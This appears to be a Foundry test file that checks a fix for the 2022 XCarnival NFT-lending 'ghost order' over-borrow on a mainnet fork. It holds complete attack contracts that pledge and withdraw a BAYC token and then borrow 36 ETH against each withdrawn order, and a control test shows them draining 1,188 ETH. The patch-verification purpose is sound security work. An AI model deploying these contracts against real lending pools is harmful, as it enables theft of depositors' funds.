// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the XCarnival ghost-order over-borrow (June 2022).
//
// The fix (patch/fix.diff): P2Controller.borrowAllowed reads the order's isWithdraw
// flag from XNFT.allOrders and reverts with "order has been withdrawn". The patched
// runtime in patch/runtime/<address>.hex is the patched P2Controller source compiled
// with the on-chain contract's exact settings (it reproduces the deployed bytecode
// before patching); it is built by crypto-training's scripts/build-poc-patch.mjs and is
// the same code the EVM Playground runs in "Patched" mode. The controller proxy
// 0xB7E2…D38A delegatecalls into that implementation address.
//
// Run offline: _shared/run_poc.sh 2022-06-XCarnival_exp --match-path test/XCarnival_patch.sol -vv

interface IBAYC {
    function setApprovalForAll(address operator, bool _approved) external;
    function transferFrom(address from, address to, uint256 tokenId) external;
    function ownerOf(uint256 tokenId) external view returns (address owner);
}

interface IXNFT {
    function counter() external returns (uint256);
    function pledge(address _collection, uint256 _tokenId, uint256 _nftType) external;
    function pledgeAndBorrow(address _collection, uint256 _tokenId, uint256 _nftType, address xToken, uint256 borrowAmount) external;
    function withdrawNFT(uint256 orderId) external;
}

interface IXToken {
    function borrow(uint256 orderId, address payable borrower, uint256 borrowAmount) external;
    function repayBorrow(uint256 orderId, address borrower, uint256 repayAmount) external payable;
    function borrowBalanceStored(uint256 orderId) external view returns (uint256);
    function totalBorrows() external view returns (uint256);
}

interface IP2Controller {
    function orderDebtStates(uint256 orderId) external view returns (address);
}

IBAYC constant BAYC = IBAYC(0xBC4CA0EdA7647A8aB7C2061c2E118A18a936f13D);
IXNFT constant XNFT = IXNFT(0xb14B3b9682990ccC16F52eB04146C3ceAB01169A); // proxy (collateral vault)
IXToken constant XTOKEN = IXToken(0xB38707E31C813f832ef71c70731ed80B45b85b2d); // ETH pool (proxy)
address constant DO_NOTHING = 0xA04EC2366641a2286782D104C448f13bF36B2304; // attacker's no-op "xToken"
uint256 constant TOKEN_ID = 5110;

/// The attack, as in test/XCarnival_exp.sol and the Playground's synthetic exploit:
/// one child per ghost order. makePledge() fake-pledges BAYC #5110 and withdraws it;
/// dumpETH() then borrows 36 ETH against the withdrawn order.
contract GhostPayload {
    uint256 public orderId;

    constructor() {
        BAYC.setApprovalForAll(address(XNFT), true);
    }

    function makePledge() external {
        XNFT.pledgeAndBorrow(address(BAYC), TOKEN_ID, 721, DO_NOTHING, 0);
        orderId = XNFT.counter();
        XNFT.withdrawNFT(orderId);
        BAYC.transferFrom(address(this), msg.sender, TOKEN_ID);
    }

    function dumpETH() external {
        XTOKEN.borrow(orderId, payable(address(this)), 36 ether);
        payable(msg.sender).transfer(address(this).balance);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }

    receive() external payable {}
}

/// The attacker's main contract. The PoC runs both phases in one transaction; here each
/// step is its own call because forge caps a single call at the fork's 30M block gas limit.
contract GhostDrain {
    GhostPayload[] public payloads;

    /// Phase 1, one iteration: a fresh child fake-pledges BAYC #5110 and withdraws it.
    function addGhostOrder() external returns (uint256 orderId) {
        GhostPayload payload = new GhostPayload();
        payloads.push(payload);
        BAYC.transferFrom(address(this), address(payload), TOKEN_ID);
        payload.makePledge();
        return payload.orderId();
    }

    /// Phase 2, one iteration: child `i` borrows 36 ETH against its withdrawn order.
    function dump(uint256 i) external {
        payloads[i].dumpETH();
    }

    receive() external payable {}
}

contract XCarnivalPatchTest is Test {
    address constant ATTACKER = 0xb7CBB4d43F1e08327A90B32A8417688C9D0B800a; // holds BAYC #5110 at the fork block
    address constant P2_CONTROLLER_IMPL = 0x34cA24ddcDAf00105a3bF10bA5AAe67953178b85;
    IP2Controller constant CONTROLLER = IP2Controller(0xB7E2300E77D81336307E36Ce68D6909e43f4D38A); // proxy
    uint256 constant ORDERS = 33;
    string constant PATCHED_RUNTIME = "patch/runtime/0x34ca24ddcdaf00105a3bf10ba5aae67953178b85.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 15_028_846);
        vm.label(address(XNFT), "XNFT");
        vm.label(address(XTOKEN), "XToken ETH pool");
        vm.label(address(CONTROLLER), "P2Controller");
        vm.label(P2_CONTROLLER_IMPL, "P2Controller (impl)");
    }

    function _applyPatch() internal {
        vm.etch(P2_CONTROLLER_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newDrain() internal returns (GhostDrain drain) {
        // CREATE2: the fork state already has code at this test contract's next CREATE address.
        drain = new GhostDrain{salt: keccak256("XCarnival_patch")}();
        vm.prank(ATTACKER);
        BAYC.transferFrom(ATTACKER, address(drain), TOKEN_ID);
    }

    /// Control: on the original controller, 33 ghost orders borrow 36 ETH each.
    function test_vulnerable_ghostOrdersDrainPool() public {
        GhostDrain drain = _newDrain();
        uint256 poolBefore = address(XTOKEN).balance;
        uint256 borrowsBefore = XTOKEN.totalBorrows();
        for (uint256 i = 0; i < ORDERS; ++i) drain.addGhostOrder();
        for (uint256 i = 0; i < ORDERS; ++i) drain.dump(i);
        emit log_named_decimal_uint("vulnerable: attacker contract ETH", address(drain).balance, 18);
        emit log_named_decimal_uint("vulnerable: pool ETH lost", poolBefore - address(XTOKEN).balance, 18);
        assertEq(address(drain).balance, 1_188 ether, "33 x 36 ETH borrowed");
        assertEq(poolBefore - address(XTOKEN).balance, 1_188 ether, "pool paid out 1,188 ETH");
        // 1,188 ETH of new debt plus the interest accrued on the existing book at the first borrow.
        assertApproxEqAbs(XTOKEN.totalBorrows() - borrowsBefore, 1_188 ether, 0.01 ether, "debt booked on ghost orders");
        assertEq(BAYC.ownerOf(TOKEN_ID), address(drain), "the attacker keeps the NFT");
    }

    /// Patched: the same attack reverts on its first real borrow; the pool keeps its ETH.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        GhostDrain drain = _newDrain();
        uint256 poolBefore = address(XTOKEN).balance;
        uint256 borrowsBefore = XTOKEN.totalBorrows();
        for (uint256 i = 0; i < ORDERS; ++i) drain.addGhostOrder(); // unchanged: 33 withdrawn orders
        assertEq(BAYC.ownerOf(TOKEN_ID), address(drain), "the attacker holds the NFT");
        for (uint256 i = 0; i < ORDERS; ++i) {
            vm.expectRevert(bytes("order has been withdrawn"));
            drain.dump(i);
        }
        emit log_named_decimal_uint("patched: attacker contract ETH", address(drain).balance, 18);
        emit log_named_decimal_uint("patched: pool ETH before", poolBefore, 18);
        emit log_named_decimal_uint("patched: pool ETH after", address(XTOKEN).balance, 18);
        assertEq(address(drain).balance, 0, "nothing borrowed");
        assertEq(address(XTOKEN).balance, poolBefore, "pool keeps its ETH");
        assertEq(XTOKEN.totalBorrows(), borrowsBefore, "no new debt");
    }

    /// Control: the fake xToken is not needed. A plain pledge() + withdrawNFT() leaves the
    /// same borrowable order on the original controller.
    function test_vulnerable_plainPledgeGhostOrderBorrows() public {
        address alice = makeAddr("alice");
        vm.prank(ATTACKER);
        BAYC.transferFrom(ATTACKER, alice, TOKEN_ID);

        vm.startPrank(alice, alice);
        BAYC.setApprovalForAll(address(XNFT), true);
        XNFT.pledge(address(BAYC), TOKEN_ID, 721);
        uint256 orderId = XNFT.counter();
        XNFT.withdrawNFT(orderId);
        XTOKEN.borrow(orderId, payable(alice), 36 ether);
        vm.stopPrank();
        emit log_named_decimal_uint("vulnerable: ETH borrowed on a withdrawn plain pledge", alice.balance, 18);
        assertEq(alice.balance, 36 ether, "borrowed against a withdrawn order");
        assertEq(BAYC.ownerOf(TOKEN_ID), alice, "and kept the NFT");
    }

    /// Patched: the plain pledge() path (no fake xToken) cannot make a borrowable ghost order either.
    function test_patched_withdrawnPlainPledgeCannotBorrow() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.prank(ATTACKER);
        BAYC.transferFrom(ATTACKER, alice, TOKEN_ID);

        vm.startPrank(alice, alice);
        BAYC.setApprovalForAll(address(XNFT), true);
        XNFT.pledge(address(BAYC), TOKEN_ID, 721);
        uint256 orderId = XNFT.counter();
        XNFT.withdrawNFT(orderId);
        assertEq(BAYC.ownerOf(TOKEN_ID), alice);
        vm.expectRevert(bytes("order has been withdrawn"));
        XTOKEN.borrow(orderId, payable(alice), 36 ether);
        vm.stopPrank();
        assertEq(alice.balance, 0);
    }

    /// Patched: an honest pledge-and-borrow, repay and withdraw still work.
    function test_patched_pledgeBorrowRepayWithdrawStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.prank(ATTACKER);
        BAYC.transferFrom(ATTACKER, alice, TOKEN_ID);
        uint256 poolBefore = address(XTOKEN).balance;

        vm.startPrank(alice, alice);
        BAYC.setApprovalForAll(address(XNFT), true);
        XNFT.pledgeAndBorrow(address(BAYC), TOKEN_ID, 721, address(XTOKEN), 10 ether);
        uint256 orderId = XNFT.counter();
        assertEq(alice.balance, 10 ether, "alice borrowed 10 ETH");
        assertEq(BAYC.ownerOf(TOKEN_ID), address(XNFT), "NFT escrowed");
        assertEq(CONTROLLER.orderDebtStates(orderId), address(XTOKEN), "debt recorded");
        assertEq(XTOKEN.borrowBalanceStored(orderId), 10 ether);

        // A second borrow on the live order is still allowed (LTV permitting).
        XTOKEN.borrow(orderId, payable(alice), 1 ether);
        assertEq(alice.balance, 11 ether);

        vm.expectRevert(bytes("order has debt"));
        XNFT.withdrawNFT(orderId);

        uint256 debt = XTOKEN.borrowBalanceStored(orderId);
        XTOKEN.repayBorrow{value: debt}(orderId, alice, debt);
        assertEq(XTOKEN.borrowBalanceStored(orderId), 0, "repaid");
        assertEq(CONTROLLER.orderDebtStates(orderId), address(0), "debt state cleared");

        XNFT.withdrawNFT(orderId);
        assertEq(BAYC.ownerOf(TOKEN_ID), alice, "NFT returned");

        // ...and the withdrawn order can no longer back a loan.
        vm.expectRevert(bytes("order has been withdrawn"));
        XTOKEN.borrow(orderId, payable(alice), 1 ether);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: honest borrow + repay, pool ETH change", address(XTOKEN).balance - poolBefore, 18);
        assertEq(address(XTOKEN).balance, poolBefore, "pool back to its starting cash");
    }
}
